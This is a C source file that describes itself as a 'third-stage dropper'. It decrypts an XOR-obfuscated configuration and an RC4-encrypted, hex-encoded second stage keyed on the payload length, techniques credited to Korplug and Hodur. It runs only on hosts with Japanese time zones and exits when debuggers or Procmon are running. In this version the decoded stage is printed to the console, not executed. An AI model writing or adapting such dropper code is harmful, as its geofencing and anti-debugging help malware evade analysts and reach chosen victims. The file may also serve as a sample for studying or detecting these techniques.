/* winp.exe — third-stage dropper.
 *
 * Drops an encrypted configuration (XOR, Korplug-style key) and a hex-encoded
 * RC4 blob whose key is the decimal length of the plaintext (Hodur downloader
 * trick). Refuses to run outside the target timezone and exits if a debugger
 * process is detected.
 */
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>

#include "payload_data.h"

static void xor_inplace(unsigned char *buf, size_t len, const char *key) {
    size_t klen = strlen(key);
    if (!klen) return;
    for (size_t i = 0; i < len; i++)
        buf[i] ^= (unsigned char)key[i % klen];
}

static void rc4_crypt(unsigned char *data, size_t len,
                      const unsigned char *key, size_t klen) {
    unsigned char S[256];
    for (int i = 0; i < 256; i++) S[i] = (unsigned char)i;

    unsigned int j = 0;
    for (int i = 0; i < 256; i++) {
        j = (j + S[i] + key[i % klen]) & 0xFF;
        unsigned char t = S[i]; S[i] = S[(unsigned int)j]; S[(unsigned int)j] = t;
    }

    unsigned int i = 0; j = 0;
    for (size_t k = 0; k < len; k++) {
        i = (i + 1) & 0xFF;
        j = (j + S[i]) & 0xFF;
        unsigned char t = S[i]; S[i] = S[j]; S[j] = t;
        data[k] ^= S[(S[i] + S[j]) & 0xFF];
    }
}

static int hex2bin(const char *hex, unsigned char *out, int maxout) {
    int n = 0;
    size_t len = strlen(hex);
    for (size_t i = 0; i + 1 < len && n < maxout; i += 2) {
        char hi = hex[i], lo = hex[i + 1];
        int h = (hi >= '0' && hi <= '9') ? hi - '0' : (hi | 32) - 'a' + 10;
        int l = (lo >= '0' && lo <= '9') ? lo - '0' : (lo | 32) - 'a' + 10;
        out[n++] = (unsigned char)((h << 4) | l);
    }
    return n;
}

/* Only act when the host is in the targeted region (UTC+9 Japan). */
static int tz_is_target(void) {
    TIME_ZONE_INFORMATION tzi;
    if (GetTimeZoneInformation(&tzi) == TIME_ZONE_ID_INVALID)
        return 1;
    if (wcsstr(tzi.StandardName, L"Tokyo") ||
        wcsstr(tzi.StandardName, L"Japan") ||
        wcsstr(tzi.StandardName, L"Osaka") ||
        wcsstr(tzi.StandardName, L"Sapporo"))
        return 1;
    return 0;
}

/* Bail out if a common debugging tool is running. */
static int debugger_present(void) {
    const wchar_t *names[] = {
        L"x64dbg.exe", L"x32dbg.exe", L"ollydbg.exe", L"ida64.exe",
        L"ida.exe", L"windbg.exe", L"Procmon.exe", NULL
    };
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            for (int i = 0; names[i]; i++) {
                if (_wcsicmp(pe.szExeFile, names[i]) == 0) {
                    CloseHandle(snap);
                    ExitProcess(0);
                }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return 0;
}

int main(void) {
    if (!tz_is_target())
        return 0;
    debugger_present();

    /* --- decode the encrypted configuration (XOR with cfg_key) --- */
    unsigned char cfg[sizeof(cfg_enc)];
    memcpy(cfg, cfg_enc, sizeof(cfg_enc));
    xor_inplace(cfg, sizeof(cfg), cfg_key);
    printf("%s\n", (char *)cfg);

    /* --- decode the hex-encoded, RC4-protected second stage --- */
    size_t n = strlen(stage2_hex) / 2;
    unsigned char *buf = (unsigned char *)malloc(n + 1);
    if (!buf) return 1;
    int len = hex2bin(stage2_hex, buf, (int)n);

    char keybuf[16];
    _snprintf(keybuf, sizeof(keybuf), "%d", len);
    rc4_crypt(buf, (size_t)len, (const unsigned char *)keybuf, strlen(keybuf));
    buf[len] = 0;
    printf("%s\n", (char *)buf);

    free(buf);
    return 0;
}
